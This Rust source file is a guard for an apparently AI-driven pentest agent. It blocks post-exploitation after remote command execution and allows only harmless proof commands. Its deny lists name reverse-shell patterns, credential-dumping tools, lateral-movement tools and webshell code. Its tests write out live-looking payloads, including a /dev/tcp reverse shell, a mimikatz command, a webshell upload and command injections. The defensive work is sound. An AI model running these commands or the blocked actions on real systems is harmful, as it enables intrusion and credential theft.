//! SRC-mode RCE post-exploitation / file-read hard guard.
//!
//! SRC engagements may prove remote command execution with a single harmless echo command
//! (`id`, `whoami`, `hostname`, `echo <nonce>`), but must not continue into post-exploitation:
//! reading files/flags/configs, uploading webshells, reverse shells, credential dumping,
//! privilege escalation, lateral movement, persistence, bulk export or destructive actions.
//!
//! This guard is enforced only in SRC mode as a hard `Deny` (red-team engagements are not
//! restricted). It complements `sql_guard.rs` and is intentionally conservative around HTTP
//! request payloads / shell commands while allowing ordinary web pentest traffic.

use serde_json::Value;
use std::sync::OnceLock;

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

fn percent_decode(raw: &str) -> String {
    let bytes = raw.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'%' && i + 2 < bytes.len() {
            if let (Some(hi), Some(lo)) = (hex_val(bytes[i + 1]), hex_val(bytes[i + 2])) {
                out.push((hi << 4) | lo);
                i += 3;
                continue;
            }
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn normalize(raw: &str) -> String {
    let decoded = percent_decode(raw);
    decoded
        .to_ascii_lowercase()
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
}

const GLOBAL_DENY: &[(&str, &str)] = &[
    ("msfvenom", "生成恶意载荷（msfvenom）"),
    ("msfconsole", "启动 Metasploit（msfconsole）"),
    ("meterpreter", "Meterpreter 会话"),
    ("cobalt strike", "Cobalt Strike C2"),
    ("cobaltstrike", "Cobalt Strike C2"),
    ("c2 beacon", "C2 Beacon"),
    ("beacon.exe", "C2 Beacon"),
    (">& /dev/tcp", "反弹 Shell（/dev/tcp 重定向）"),
    (">& /dev/udp", "反弹 Shell（/dev/udp 重定向）"),
    ("<>/dev/tcp", "反弹 Shell（/dev/tcp 双向重定向）"),
    ("<>/dev/udp", "反弹 Shell（/dev/udp 双向重定向）"),
    ("nc -e", "反弹 Shell（nc -e）"),
    ("ncat -e", "反弹 Shell（ncat -e）"),
    ("netcat -e", "反弹 Shell（netcat -e）"),
    ("nc -c", "反弹 Shell（nc -c）"),
    ("bash -i", "交互式反弹 Shell（bash -i）"),
    ("sh -i", "交互式反弹 Shell（sh -i）"),
    ("socat ", "socat 隧道/反弹 Shell"),
    ("pty.spawn(", "伪终端反弹 Shell（pty.spawn）"),
    ("fsockopen(", "PHP 反弹 Shell（fsockopen）"),
    ("mimikatz", "凭据窃取（mimikatz）"),
    ("sekurlsa", "凭据窃取（sekurlsa）"),
    ("procdump", "凭据窃取（procdump）"),
    ("lsass", "LSASS 凭据访问"),
    ("hashdump", "凭据/哈希导出（hashdump）"),
    ("ntdsutil", "导出域控数据库（ntdsutil）"),
    ("ms14-068", "域提权（MS14-068）"),
    ("ms17-010", "永恒之蓝/MS17-010"),
    ("eternalblue", "永恒之蓝/EternalBlue"),
    ("zerologon", "域提权（Zerologon）"),
    ("petitpotam", "域提权（PetitPotam）"),
    ("printnightmare", "提权（PrintNightmare）"),
    ("juicypotato", "本地提权（JuicyPotato）"),
    ("godpotato", "本地提权（GodPotato）"),
    ("roguepotato", "本地提权（RoguePotato）"),
    ("sweetpotato", "本地提权（SweetPotato）"),
    ("psexec", "横向移动（PsExec）"),
    ("wmiexec", "横向移动（WMIExec）"),
    ("smbexec", "横向移动（SMBExec）"),
    ("atexec", "横向移动（AtExec）"),
    ("evil-winrm", "横向移动（Evil-WinRM）"),
    ("impacket", "横向移动/域攻击工具（Impacket）"),
    ("crackmapexec", "横向移动（CrackMapExec）"),
    ("nxc ", "横向移动（NetExec）"),
    ("admin$", "访问 SMB 管理共享（ADMIN$）"),
    ("c$", "访问 SMB 系统共享（C$）"),
    ("mysqldump", "数据库批量导出（mysqldump）"),
    ("crontab", "持久化（crontab）"),
    ("authorized_keys", "持久化（authorized_keys）"),
    ("schtasks", "持久化（计划任务 schtasks）"),
    ("systemctl enable", "持久化（systemd）"),
    ("update-rc.d", "持久化（init 脚本）"),
    ("reg add", "注册表修改/持久化（reg add）"),
    ("pg_dump", "数据库批量导出（pg_dump）"),
    ("mongodump", "数据库批量导出（mongodump）"),
    ("eval($_", "Webshell 代码（eval($_POST/$_GET)）"),
    ("base64_decode($_", "Webshell 代码（base64_decode）"),
    ("assert($_", "Webshell 代码（assert）"),
    ("system($_", "Webshell 代码（system）"),
    ("shell_exec($_", "Webshell 代码（shell_exec）"),
    ("passthru($_", "Webshell 代码（passthru）"),
];

const SENSITIVE_FILE_READ: &[(&str, &str)] = &[
    ("cat flag", "读取 flag 文件"),
    ("cat /flag", "读取 flag 文件"),
    ("type flag", "读取 flag 文件"),
    ("type c:\\flag", "读取 flag 文件"),
    ("more flag", "读取 flag 文件"),
    ("head flag", "读取 flag 文件"),
    ("tail flag", "读取 flag 文件"),
    ("cat /etc/passwd", "读取系统敏感文件 /etc/passwd"),
    ("type c:\\windows\\win.ini", "读取系统敏感配置"),
    ("cat /etc/shadow", "读取系统凭据 /etc/shadow"),
    ("cat .env", "读取环境配置文件 .env"),
    ("cat web.config", "读取 web.config 配置"),
    ("cat config.php", "读取 config.php 配置"),
    ("cat wp-config.php", "读取 wp-config.php 配置"),
    ("cat id_rsa", "读取 SSH 私钥"),
    ("cat authorized_keys", "读取 authorized_keys"),
    ("cat ntds.dit", "读取域控数据库 ntds.dit"),
    ("ls flag", "列出/探测 flag 文件"),
    ("ls /flag", "列出/探测 flag 文件"),
    ("cat secret", "读取 secret 文件"),
    ("cat backup", "读取备份文件"),
    ("file:///flag", "通过 file:// 读取 flag"),
    ("file:///etc/passwd", "通过 file:// 读取 /etc/passwd"),
    ("file_get_contents('/flag", "通过 file_get_contents 读取 flag"),
    ("file_get_contents(\"/flag", "通过 file_get_contents 读取 flag"),
    ("file_get_contents('/etc/passwd", "通过 file_get_contents 读取系统文件"),
    ("readfile('/flag", "通过 readfile 读取 flag"),
    ("readfile(\"/flag", "通过 readfile 读取 flag"),
];

const SHELL_REDIRECT_SENSITIVE: &[(&str, &str)] = &[
    ("/etc/passwd", "访问系统敏感文件 /etc/passwd"),
    ("/etc/shadow", "访问系统敏感文件 /etc/shadow"),
    ("/.env", "访问环境配置文件 .env"),
    ("/web.config", "访问 web.config 配置"),
];

const ALLOWED_PROOF_COMMANDS: &[&str] = &[
    "id",
    "whoami",
    "hostname",
    "pwd",
    "uname",
    "uname -a",
    "uname -m",
    "uname -r",
    "whoami /all",
];

fn is_allowed_proof_command(command: &str) -> bool {
    let c = command.trim();
    if c.is_empty() {
        return false;
    }
    if ALLOWED_PROOF_COMMANDS.contains(&c) {
        return true;
    }
    // `echo <simple marker>` is the only other harmless proof we allow.
    if let Some(rest) = c.strip_prefix("echo ") {
        let marker = rest.trim();
        return !marker.is_empty()
            && marker.len() <= 64
            && marker.chars().all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '.' | '_' | '-'));
    }
    false
}

fn command_word_is_dangerous(word: &str) -> bool {
    matches!(
        word,
        "cat"
            | "type"
            | "more"
            | "less"
            | "head"
            | "tail"
            | "ls"
            | "dir"
            | "find"
            | "grep"
            | "strings"
            | "xxd"
            | "od"
            | "base64"
            | "curl"
            | "wget"
            | "rm"
            | "del"
            | "tar"
            | "zip"
            | "7z"
            | "bash"
            | "sh"
            | "powershell"
            | "cmd"
            | "python"
            | "python3"
            | "perl"
            | "php"
            | "nc"
            | "ncat"
            | "netcat"
            | "socat"
            | "touch"
            | "chmod"
            | "chown"
            | "cp"
            | "mv"
            | "scp"
            | "ssh"
            | "wmic"
            | "net"
            | "reg"
            | "schtasks"
            | "crontab"
            | "mimikatz"
            | "procdump"
            | "psexec"
            | "whoami"
            | "id"
            | "hostname"
            | "pwd"
            | "echo"
    )
}

fn analyze_executable_value(raw: &str) -> Option<String> {
    let value = normalize(raw);
    if value.is_empty() || is_allowed_proof_command(&value) {
        return None;
    }
    if let Some(reason) = contains_any(&value, GLOBAL_DENY) {
        return Some(format!("RCE 后利用/越界行为（{reason}）"));
    }
    if let Some(reason) = contains_any(&value, SENSITIVE_FILE_READ) {
        return Some(format!("RCE 后文件读取（{reason}）"));
    }
    Some(format!(
        "RCE 命令执行超出无害证明范围（仅允许 id/whoami/hostname/pwd/echo 等无害命令，收到：{}）",
        truncate_display(&value)
    ))
}

fn contains_any(haystack: &str, needles: &[(&str, &str)]) -> Option<String> {
    for (needle, reason) in needles {
        if haystack.contains(needle) {
            return Some((*reason).to_string());
        }
    }
    None
}

fn has_sensitive_file_read(text: &str) -> Option<String> {
    // Reject file reads targeting flags / credentials / app configs, including when embedded in
    // an injection command such as `127.0.0.1; cat flag.txt`.
    if let Some(hit) = contains_any(text, SENSITIVE_FILE_READ) {
        return Some(hit);
    }
    // A read/list command + sensitive path in the same string.
    if let Some(idx) = text.find("flag.txt") {
        let left = &text[..idx];
        let near = &left[left.len().saturating_sub(80)..];
        if ["cat", "type", "more", "less", "head", "tail", "ls", "dir", "grep", "strings", "xxd", "od", "base64"]
            .iter()
            .any(|cmd| near.contains(&format!(" {cmd} ")) || near.ends_with(cmd))
        {
            return Some("读取 flag.txt 文件".to_string());
        }
    }
    if let Some(hit) = contains_any(text, SHELL_REDIRECT_SENSITIVE) {
        let left = &text[..text.find(hit.as_str()).unwrap_or(0)];
        let near = &left[left.len().saturating_sub(80)..];
        if ["cat", "type", "more", "less", "head", "tail", "ls", "dir", "grep", "file_get_contents", "readfile", "fopen"]
            .iter()
            .any(|cmd| near.contains(&format!(" {cmd} ")) || near.ends_with(cmd))
        {
            return Some(hit);
        }
    }
    None
}

fn analyze_shell_segment(segment: &str) -> Option<String> {
    let trimmed = segment.trim();
    if trimmed.is_empty() {
        return None;
    }
    // Only inspect segments that start with a shell-command-looking word (plain URL query
    // separators like `&b=2` must stay untouched).
    let word: String = trimmed
        .chars()
        .take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | '/'))
        .collect();
    let word_lower = word.to_ascii_lowercase();
    let after_word = &trimmed[word.len()..];
    if after_word.starts_with('=') || after_word.starts_with('&') {
        return None;
    }
    let base = word_lower.rsplit('/').next().unwrap_or(&word_lower);
    if !command_word_is_dangerous(base) && !ALLOWED_PROOF_COMMANDS.contains(&word_lower.as_str()) {
        return None;
    }
    if let Some(reason) = contains_any(&normalize(trimmed), GLOBAL_DENY) {
        return Some(format!("RCE 后利用/越界行为（{reason}）"));
    }
    if let Some(reason) = has_sensitive_file_read(&normalize(trimmed)) {
        return Some(format!("RCE 后文件读取（{reason}）"));
    }
    let proofish = trimmed
        .strip_prefix("echo ")
        .is_some_and(|rest| {
            let m = rest.trim();
            !m.is_empty() && m.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
        })
        || ALLOWED_PROOF_COMMANDS.contains(&normalize(trimmed).as_str());
    if proofish {
        return None;
    }
    Some(format!(
        "RCE 命令执行超出无害证明范围（仅允许 id/whoami/hostname/pwd/echo 等无害命令，收到：{}）",
        truncate_display(&normalize(trimmed))
    ))
}

fn truncate_display(text: &str) -> String {
    let trimmed = text.trim();
    if trimmed.chars().count() <= 80 {
        trimmed.to_string()
    } else {
        format!("{}…", trimmed.chars().take(80).collect::<String>())
    }
}

fn command_key_regex() -> &'static regex::Regex {
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    RE.get_or_init(|| {
        regex::Regex::new(
            r#"(?i)(?:["']?(?:command|cmd|exec|shell)["']?\s*[:=]\s*["'])([^"']{1,500})["']|(?:^|[?&])(?:command|cmd|exec|shell)=([^&"'\s]{1,500})"#,
        )
        .expect("valid rce guard command regex")
    })
}

fn analyze_keyed_commands(text: &str) -> Option<String> {
    let normalized = normalize(text);
    // Also run against the raw text so quoted spaces in JSON/body payloads are preserved.
    for haystack in [text, normalized.as_str()] {
        for caps in command_key_regex().captures_iter(haystack) {
            let value = caps.get(1).or_else(|| caps.get(2)).map(|m| m.as_str()).unwrap_or("");
            if let Some(reason) = analyze_executable_value(value) {
                return Some(reason);
            }
        }
    }
    None
}

fn separator_regex() -> &'static regex::Regex {
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    RE.get_or_init(|| {
        regex::Regex::new(r"(?i)(?:&&|\|\||[;&|`]|\$\()\s*([a-z][a-z0-9_./-]{0,40})\b")
            .expect("valid rce guard separator regex")
    })
}

fn analyze_shell_injections(text: &str) -> Option<String> {
    let normalized = normalize(text);
    for caps in separator_regex().captures_iter(&normalized) {
        let Some(word_match) = caps.get(1) else { continue };
        let word = word_match.as_str();
        let base = word.rsplit('/').next().unwrap_or(word);
        if !command_word_is_dangerous(base) && !ALLOWED_PROOF_COMMANDS.contains(&word) {
            continue;
        }
        let start = word_match.start();
        let tail = &normalized[start..];
        // Stop at the next separator / quote-ish boundary; enough to classify the injected command.
        let end = tail
            .find(|c: char| matches!(c, ';' | '&' | '|' | '`' | '\n' | '\r' | '"' | '\''))
            .unwrap_or(tail.len());
        if let Some(reason) = analyze_shell_segment(&tail[..end]) {
            return Some(reason);
        }
    }
    None
}

fn detect_webshell_upload(text: &str) -> Option<String> {
    let normalized = normalize(text);
    let webshell_ext = ["php", "phtml", "jsp", "jspx", "asp", "aspx", "exe", "dll"];
    let looks_like_upload = normalized.contains("curl ")
        && (normalized.contains(" -f ") || normalized.contains("--form") || normalized.contains(" -t ") || normalized.contains("--upload-file"));
    if looks_like_upload {
        for ext in webshell_ext {
            if normalized.contains(&format!(".{ext}"))
                && (normalized.contains("@") || normalized.contains("file=") || normalized.contains("filename="))
            {
                return Some(format!("上传可执行/Webshell 文件（.{ext}）"));
            }
        }
    }
    if normalized.contains("upload_file")
        && webshell_ext.iter().any(|ext| normalized.contains(&format!(".{ext}")))
    {
        return Some("上传可执行/Webshell 文件（upload_file）".to_string());
    }
    if normalized.contains("<?php") && ["eval(", "system(", "assert(", "base64_decode(", "shell_exec(", "passthru("].iter().any(|n| normalized.contains(n)) {
        return Some("写入/提交 PHP Webshell 内容".to_string());
    }
    None
}

/// Detect SRC-redline RCE post-exploitation in arbitrary request payload text.
pub fn detect_rce_post_exploit_text(raw: &str) -> Option<String> {
    if raw.trim().is_empty() {
        return None;
    }
    let text = normalize(raw);
    if let Some(reason) = detect_webshell_upload(&text) {
        return Some(reason);
    }
    if let Some(reason) = contains_any(&text, GLOBAL_DENY) {
        return Some(format!("RCE 后利用/越界行为（{reason}）"));
    }
    if let Some(reason) = has_sensitive_file_read(&text) {
        return Some(format!("RCE 后文件读取（{reason}）"));
    }
    if let Some(reason) = analyze_keyed_commands(raw) {
        return Some(reason);
    }
    if let Some(reason) = analyze_shell_injections(raw) {
        return Some(reason);
    }
    None
}

/// True when the bash command invokes an HTTP/network client that can carry a remote command
/// payload. Plain local shell commands / recon pipelines are not treated as RCE transports.
fn has_remote_request_context(command: &str) -> bool {
    let lower = command.to_ascii_lowercase();
    [
        "curl ",
        "curl\t",
        "wget ",
        "wget\t",
        "requests",
        "urllib",
        "httpx",
        "http.client",
        "invoke-webrequest",
        "invoke-restmethod",
        "fetch(",
        "curl_exec(",
        "socket.",
        "nc ",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
}

/// Scan a shell command once, returning quoted spans (which may span lines for valid
/// multi-line heredoc/`-c` arguments) and the remaining unquoted text with quoted spans
/// masked out.
fn scan_quoted_and_unquoted(raw: &str) -> (Vec<&str>, String) {
    let bytes = raw.as_bytes();
    let mut quoted = Vec::new();
    let mut unquoted: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if b != b'\'' && b != b'"' {
            unquoted.push(b);
            i += 1;
            continue;
        }
        let quote = b;
        let start = i + 1;
        let mut j = start;
        while j < bytes.len() {
            if bytes[j] == b'\\' && quote == b'"' {
                j = j.saturating_add(2);
                continue;
            }
            if bytes[j] == quote {
                break;
            }
            j += 1;
        }
        if j <= bytes.len() {
            quoted.push(&raw[start..j.min(bytes.len())]);
        }
        unquoted.push(b' ');
        if j >= bytes.len() {
            break;
        }
        i = j.saturating_add(1);
    }
    (quoted, String::from_utf8_lossy(&unquoted).into_owned())
}

fn bare_url_regex() -> &'static regex::Regex {
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    RE.get_or_init(|| {
        regex::Regex::new(r#"(?i)https?://[^\s'"<>]+"#).expect("valid rce guard url regex")
    })
}

fn data_arg_regex() -> &'static regex::Regex {
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    RE.get_or_init(|| {
        regex::Regex::new(r#"(?is)(?:--data(?:-urlencode|-raw|-binary)?|-d)\s+(?:'([^']*)'|"([^"]*)")"#)
            .expect("valid rce guard data-arg regex")
    })
}

/// Inspect actual remote request payloads embedded in a bash command (JSON/form data args,
/// URL query strings). This deliberately avoids parsing the whole bash command as a shell
/// payload: ordinary local pipelines (`... | head -30`) and multi-line quoted scripts are not
/// remote command injection.
fn analyze_remote_payloads(command: &str) -> Option<String> {
    if let Some(reason) = analyze_keyed_commands(command) {
        return Some(reason);
    }
    for caps in data_arg_regex().captures_iter(command) {
        let value = caps.get(1).or_else(|| caps.get(2)).map(|m| m.as_str()).unwrap_or("");
        if let Some(reason) = analyze_shell_injections(value) {
            return Some(reason);
        }
    }
    let (quoted, unquoted) = scan_quoted_and_unquoted(command);
    for segment in quoted {
        // Only inspect quoted spans that actually carry a URL; shell scripts/heredocs or
        // local `echo` strings without a URL are not remote request payloads.
        let lower = segment.to_ascii_lowercase();
        if (lower.contains("http://") || lower.contains("https://"))
            && let Some(reason) = analyze_shell_injections(segment)
        {
            return Some(reason);
        }
    }
    for token in bare_url_regex().find_iter(&unquoted) {
        if let Some(reason) = analyze_shell_injections(token.as_str()) {
            return Some(reason);
        }
    }
    None
}

/// Detect SRC-redline RCE post-exploitation in a bash command line.
///
/// A bash command is ordinary local shell scripting: its top-level `;`, `&&` and `|`
/// operators and multi-line quoted source blocks are not remote RCE payloads. Shell-injection
/// analysis is limited to actual request payload carriers (URLs, `-d` / `--data*` arguments),
/// while file-read, webshell and dangerous-tool checks still inspect the full command.
pub fn detect_src_rce_post_exploit_command(command: &str) -> Option<String> {
    if command.trim().is_empty() {
        return None;
    }
    let text = normalize(command);
    if let Some(reason) = detect_webshell_upload(&text) {
        return Some(reason);
    }
    if let Some(reason) = contains_any(&text, GLOBAL_DENY) {
        return Some(format!("RCE 后利用/越界行为（{reason}）"));
    }
    if let Some(reason) = has_sensitive_file_read(&text) {
        return Some(format!("RCE 后文件读取（{reason}）"));
    }
    if has_remote_request_context(command)
        && let Some(reason) = analyze_remote_payloads(command)
    {
        return Some(reason);
    }
    None
}

fn walk_value(value: &Value, key: Option<&str>, found: &mut Option<String>) {
    if found.is_some() {
        return;
    }
    match value {
        Value::String(s) => {
            // A JSON/body field literally named command/cmd/exec/shell is an executable
            // injection payload; evaluate its command value rather than treating the whole
            // request as a program.
            if let Some(k) = key {
                let lower_key = k.to_ascii_lowercase();
                if matches!(lower_key.as_str(), "command" | "cmd" | "exec" | "shell") {
                    if let Some(reason) = analyze_executable_value(s) {
                        *found = Some(reason);
                        return;
                    }
                }
            }
            *found = detect_rce_post_exploit_text(s);
        }
        Value::Array(items) => {
            for item in items {
                walk_value(item, None, found);
                if found.is_some() {
                    return;
                }
            }
        }
        Value::Object(map) => {
            for (k, v) in map {
                walk_value(v, Some(k.as_str()), found);
                if found.is_some() {
                    return;
                }
            }
        }
        _ => {}
    }
}

/// Detect SRC-redline RCE post-exploitation in a structured tool input (browser /
/// traffic_replay / web_fetch). Bash tools should call
/// [`detect_src_rce_post_exploit_command`] instead (its `command` key is the whole command).
pub fn detect_src_rce_post_exploit_value(value: &Value) -> Option<String> {
    let mut found = None;
    walk_value(value, None, &mut found);
    found
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn allows_harmless_rce_proof_commands() {
        for cmd in [
            "curl 'http://t/exec/ping/bash?ip=127.0.0.1;id'",
            "curl -s 'http://t/api/cmd' -d '{\"command\":\"whoami\"}'",
            "curl -s 'http://t/api/cmd' -d '{\"command\":\"id\"}'",
            "curl -s 'http://t/exec/ping/bash?ip=127.0.0.1;echo oxsy123'",
        ] {
            let reason = detect_src_rce_post_exploit_command(cmd);
            assert!(reason.is_none(), "must allow: {cmd}
reason={reason:?}");
        }
    }

    #[test]
    fn allows_ordinary_local_shell_recon_pipelines() {
        for cmd in [
            r#"B="http://192.168.111.10:8088/api/jolokia"; A="-u admin:admin -H Origin:http://192.168.111.10:8088
echo "=== /api/jolokia without auth?"; curl -s -o /dev/null -w '%{http_code}
' -m 8 "$B/version"
echo "=== OS ProcessCpuTime & fd count"; curl -s $A "$B/read/java.lang:type=OperatingSystem/OpenFileDescriptorCount"; echo
echo "=== search for wildcard all MBeans with attribute flag"; curl -s $A "$B/search/*:*" | python3 -c "import sys,json;print(len(json.load(sys.stdin)['value']))"
echo "=== check other 192.168.111.25 paths? scope says 192.168.111.25 allowed - try 8088"; curl -s -o /dev/null -w '%{http_code}
' -m 6 "http://192.168.111.25:8088/" 2>&1"#,
            r#"H='Origin: http://192.168.111.10:8088'
curl -sS -m 12 -u admin:admin -H "$H" 'http://192.168.111.10:8088/api/jolokia/list/org.apache.activemq/brokerName=localhost,type=Broker' | python3 -c "
import sys,json
d=json.load(sys.stdin)
v=d.get('value',{})
for k,ops in v.get('op',{}).items():
    print(k, [a['name'] for a in ops.get('args',[])][:6])
print('--- attrs ---')
print(list(v.get('attr',{}).keys())[:60])
" 2>/dev/null | head -80"#,
            "ping -c 1 -W 2 192.168.111.25; ping -c 1 -W 2 192.168.111.10; ip addr show | head -30",
            "ip route; cat /etc/hosts | head -20",
            "nmap -sV -p 8088 192.168.111.10 | head -40",
            "curl -sS http://192.168.111.10:8088/ | head -20",
            "for i in 1 2 3; do curl -sS http://192.168.111.10:8088/ | head -5; sleep 1; done",
            "for h in 192.168.111.25 192.168.111.10; do timeout 3 bash -c \"echo > /dev/tcp/$h/80\" 2>&1 && echo 80 open; done",
            "nc -zv -w 2 192.168.111.10 8088",
            "curl -sS http://192.168.111.10:8088/beacon | head -20",
            "echo command=\"ls\"",
            r#"B="http://192.168.111.10:8088/api/jolokia"; A="-u admin:admin -H Origin:http://192.168.111.10:8088
echo "=== /api/jolokia without auth?"; curl -s -o /dev/null -w '%{http_code}
' -m 8 "$B/version"
echo "=== OS ProcessCpuTime & fd count"; curl -s $A "$B/read/java.lang:type=OperatingSystem/OpenFileDescriptorCount"; echo
echo "=== search for wildcard all MBeans with attribute flag"; curl -s $A "$B/search/*:*" | python3 -c "import sys,json;print(len(json.load(sys.stdin)['value']))"
echo "=== check other 192.168.111.25 paths? scope says 192.168.111.25 allowed - try 8088"; curl -s -o /dev/null -w '%{http_code}
' -m 6 "http://192.168.111.25:8088/" 2>&1"#,
        ] {
            let reason = detect_src_rce_post_exploit_command(cmd);
            assert!(
                reason.is_none(),
                "must allow ordinary local shell command: {cmd}
reason={reason:?}"
            );
        }
    }

    #[test]
    fn denies_rce_file_read_and_post_exploitation_commands() {
        for (cmd, needle) in [
            ("curl -s 'http://t/api/cmd' -d '{\"command\":\"ls\"}'", "超出无害证明"),
            ("curl -s 'http://t/api/cmd' -d '{\"command\":\"cat flag.txt\"}'", "文件读取"),
            ("curl -s --get --data-urlencode 'ip=127.0.0.1; ls' 'http://t/exec/ping/bash'", "超出无害证明"),
            ("curl -s 'http://t/exec/ping/bash?ip=127.0.0.1;cat%20/flag'", "文件读取"),
            ("curl -s 'http://t/c' -d '{\"command\":\"id;cat flag.txt\"}'", "文件读取"),
            ("curl -F 'file=@/tmp/shell.php' 'http://t/upload'", "Webshell"),
            ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "/dev/tcp"),
            ("python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", "pty.spawn"),
            ("mimikatz.exe sekurlsa::logonpasswords", "mimikatz"),
            ("impacket-psexec admin@10.0.0.2", "PsExec"),
            ("reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x", "RCE 后利用"),
            ("crontab -e", "RCE 后利用"),
        ] {
            let reason = detect_src_rce_post_exploit_command(cmd);
            assert!(reason.is_some(), "must deny: {cmd}");
            let reason = reason.unwrap();
            assert!(reason.contains(needle), "{cmd} => {reason}");
        }
    }

    #[test]
    fn denies_rce_post_exploit_values_for_http_tools() {
        let input = json!({
            "url": "http://target/api/cmd",
            "method": "POST",
            "body": "{\"command\":\"cat flag.txt\"}"
        });
        assert!(detect_src_rce_post_exploit_value(&input).is_some());
        let proof = json!({
            "url": "http://target/api/cmd",
            "method": "POST",
            "body": "{\"command\":\"id\"}"
        });
        assert!(detect_src_rce_post_exploit_value(&proof).is_none());
    }

    #[test]
    fn allows_ordinary_src_request_payloads() {
        for input in [
            json!({"url": "http://target/api/items?id=1' AND 1=1--"}),
            json!({"url": "http://target/api/users/2", "method": "GET"}),
            json!({"url": "http://target/api/upload", "method": "POST", "body": "file=test.png"}),
            json!({"url": "http://target/api/search", "method": "POST", "body": "q=hello&page=1"}),
        ] {
            assert!(detect_src_rce_post_exploit_value(&input).is_none(), "must allow: {input}");
        }
    }
}
